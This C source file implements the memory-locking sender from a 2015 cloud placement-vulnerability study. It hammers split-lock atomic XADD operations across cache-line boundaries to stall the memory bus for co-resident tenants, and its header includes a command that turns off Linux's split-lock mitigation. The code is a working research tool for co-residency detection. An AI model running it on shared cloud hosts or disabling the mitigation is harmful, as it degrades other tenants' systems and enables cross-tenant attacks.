/*
 * mem_lock_sender.c — Memory Locking Sender
 *
 * Implements the sender from Figure 3 of:
 *   Varadarajan et al., "A Placement Vulnerability Study in Multi-Tenant
 *   Public Clouds", USENIX Security 2015.
 *
 * Mechanism: atomic XADD on addresses that cross a 64-byte cache line
 * boundary forces the CPU to assert LOCK# on the memory bus, stalling
 * all other memory traffic on that physical machine.  A co-resident
 * receiver detects the resulting DRAM bandwidth drop.
 *
 * Build (MinGW / GCC):
 *   gcc -O2 -o mem_lock_sender mem_lock_sender.c
 *
 * Windows split-lock note: Windows serialises split-locked operations
 * silently (no exception), so this works as-is.  On Linux kernel >= 5.8
 * you may need: echo 0 | sudo tee /proc/sys/kernel/split_lock_mitigate
 */

#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <signal.h>

#ifdef _WIN32
#  include <windows.h>
#  define SLEEP_MS(ms) Sleep(ms)
#else
#  include <unistd.h>
#  define SLEEP_MS(ms) usleep((ms) * 1000)
#endif

/* Number of cache lines to hammer per inner loop pass. */
#define N_LINES 256

static volatile int g_running = 1;

#ifdef _WIN32
static BOOL WINAPI ctrl_handler(DWORD t) { (void)t; g_running = 0; return TRUE; }
#else
static void sig_handler(int s) { (void)s; g_running = 0; }
#endif

/*
 * Perform an atomic 64-bit add on an address that is known to straddle
 * a cache line boundary (address % 64 == 56 means bytes [56..63] of one
 * line and [0..7] of the next).
 *
 * Uses GNU inline asm with the LOCK prefix.  The "+r" constraint puts
 * the addend in a register; the "r" constraint passes the pointer.
 * "memory" clobber prevents the compiler reordering anything around it.
 */
static inline void locked_xadd_splitlock(volatile char *addr)
{
    int64_t addend = 1;
    __asm__ volatile(
        "lock xaddq %[v], (%[p])"
        : [v] "+r" (addend)
        : [p] "r"  (addr)
        : "memory"
    );
}

int main(int argc, char *argv[])
{
    (void)argc; (void)argv;

#ifdef _WIN32
    SetConsoleCtrlHandler(ctrl_handler, TRUE);
#else
    signal(SIGINT,  sig_handler);
    signal(SIGTERM, sig_handler);
#endif

    /*
     * Allocate (N_LINES + 2) cache lines so we have room to place one
     * split-lock target per cache line without going out of bounds.
     * Over-allocate by 64 bytes to allow manual cache-line alignment.
     */
    size_t alloc_sz = (size_t)(N_LINES + 2) * 64 + 64;
    char *raw = calloc(1, alloc_sz);
    if (!raw) { perror("calloc"); return 1; }

    /* Align to cache-line boundary. */
    char *base = (char *)(((uintptr_t)raw + 63) & ~(uintptr_t)63);

    /*
     * Each atomic op targets byte 56 of cache line i.
     * An 8-byte access at [56..63] spills into bytes [0..7] of the
     * next cache line, locking the bus.
     *
     *   base + i*64 + 56   (i = 0 .. N_LINES-1)
     */
    printf("Memory Locking Sender\n");
    printf("  Buffer base : %p\n", (void *)base);
    printf("  Split-lock  : byte 56 of each of %d cache lines\n", N_LINES);
    printf("  Press Ctrl+C to stop.\n\n");

    uint64_t outer = 0;
    while (g_running) {
        for (int i = 0; i < N_LINES; i++) {
            locked_xadd_splitlock(base + (size_t)i * 64 + 56);
        }
        outer++;

        /* Print throughput every ~1 million passes. */
        if (outer % 1000000 == 0) {
            printf("\r  %llu G atomic ops sent  ",
                   (unsigned long long)(outer / 1000000ULL) *
                   (unsigned long long)N_LINES / 1000ULL);
            fflush(stdout);
        }
    }

    printf("\nStopped. Outer loops: %llu\n", (unsigned long long)outer);
    free(raw);
    return 0;
}
